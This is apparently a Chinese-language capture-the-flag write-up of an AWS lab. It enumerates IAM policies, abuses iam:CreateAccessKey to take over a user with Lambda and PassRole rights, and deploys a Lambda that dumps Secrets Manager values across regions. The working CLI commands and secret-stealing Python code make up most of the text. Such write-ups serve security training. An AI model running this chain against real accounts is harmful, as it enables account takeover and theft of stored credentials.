

### 攻击链路：

1.当前用户policy枚举，发现CreateAccessKey和IAMReadOnlyAccess

2.枚举高权限用户（lambda任意访问resource），创建密钥接管该用户

3.上传恶意函数窃取sm数据

# 信息搜集

#### 阶段 1：权限枚举 — 我现在能做什么？

###### 把AK和SK写入profile ,然后查看用户名字为`cg-pentest-lab`

![](images/c629dbc9067f248932996151652d6a5fdddc162c.png)

###### 查看用户内联策略

内联策略生命周期跟着宿主走：删掉这个用户，这条内联策略直接消失；没有独立的arn

不能 “附加” 给别的主体，只能属于当前这个用户。

```bash
aws iam get-user-policy --user-name cg-pentest-lab  --policy-name cg-pentest-create-access-key-lab --profile mapper
```

![](images/d5f854607c59cd89cdc6865aae83f4bd488467cd.png)

`iam:CreateAccessKey`，允许给任意 IAM user 或 role新建 AK/SK

⚠️注意：我们当前也是IAM用户`"Arn": "arn:aws:iam::461451174369:user/cg-pentest-lab"`

#### 所以下一步应该是横向成为高权限IAM用户



###### 查看托管策略

属于独立资源对象：被赋予了arn，它有自己的生命周期，不依附于某一个用户。就算删掉用户，这个策略本身还在，可以把托管策略附加给其他用户、角色、组，也可以拆下来；

```bash
 aws iam list-attached-user-policies --user-name cg-pentest-lab --profile mapper
```

![](images/da9d06e14d4f8d9219bacb872c068071705a97bd.png)

`IAMReadOnlyAccess`：可以读 IAM 很多配置（枚举账号里的用户、角色）寻找权限提升路径



##### 利用附加策略`IAMReadOnlyAccess`列出IAM users,然后利用内联策略`CreateAccessKey`给某个高权限的IMA用户创建一个AK|SK，直接接管这个用户

###### 但是发现的IAM用户有100个，手动查看每一个用户的策略很慢，直接让ai找提权点

```bash
{
            "Path": "/",
            "UserName": "cg-vfwexosk-lab",
            "UserId": "AIDAWW4FCEHQRECM3KXMF",
            "Arn": "arn:aws:iam::461451174369:user/cg-vfwexosk-lab",
            "CreateDate": "2026-12-11T05:23:05+00:00",
            "UserPolicyList": [
                {
                    "PolicyName": "cg-lambda-developer-policy-lab",
                    "PolicyDocument": {
                        "Version": "2012-10-17",
                        "Statement": [
                            {
                                "Action": [
                                    "lambda:CreateFunction",
                                    "lambda:InvokeFunction"
                                ],
                                "Effect": "Allow",
                                "Resource": "*"
                            },
                            {
                                "Action": "iam:PassRole",
                                "Effect": "Allow",
                                "Resource": "arn:aws:iam::461451174369:role/cg-LambdaAdminExecutionRole-lab"
```

#### `说明：这个cg-vfwexosk-lab user 的内联策略里可以把cg-LambdaAdminExecutionRole-lab这个role 传给 lambda 使用`



#### 2.横向移动

先接管这个`cg-vfwexosk-lab`账户

```bash
aws iam create-access-key --user-name cg-vfwexosk-lab --profile mapper
```

![](images/eff004858ec2ac336ba2ebc1a0413ff4b33c33f4.png)

![](images/52ca3f304780d69f004f8efa1dab708986c4385a.png)



### 3.构造恶意lambda执行函数窃取sm敏感数据

让lambda执行恶意函数窃取**Secrets Manager**里面的敏感信息

```python
import boto3
def handler(event, context):
    out = {}
    for r in ['us-east-1','us-west-2','us-east-2','eu-west-1','eu-central-1']:
        try:
            sm = boto3.client('secretsmanager', region_name=r)
            for s in sm.list_secrets().get('SecretList', []):
                out[r + ':' + s['Name']] = sm.get_secret_value(SecretId=s['ARN']).get('SecretString')
        except Exception:
            pass
    return out

```

创建lamdba函数

```bash
aws --profile priv --region us-east-1 lambda create-function --function-name cg-lab-steal \
  --runtime python3.12 --role arn:aws:iam::461451174369:role/cg-LambdaAdminExecutionRole-lab \
  --handler steal.handler --zip-file fileb://steal.zip
```



调用函数拿数据

```bash
aws --profile priv --region us-east-1 lambda invoke \
  --function-name cg-lab-steal \
  --payload '{}' \
  --cli-binary-format raw-in-base64-out \
  /tmp/out.json
```

结果

```bash
us-east-1:cg-admin-flag-lab = HSM{44c9f2969e2b49e19c9575ec081608a9}
```


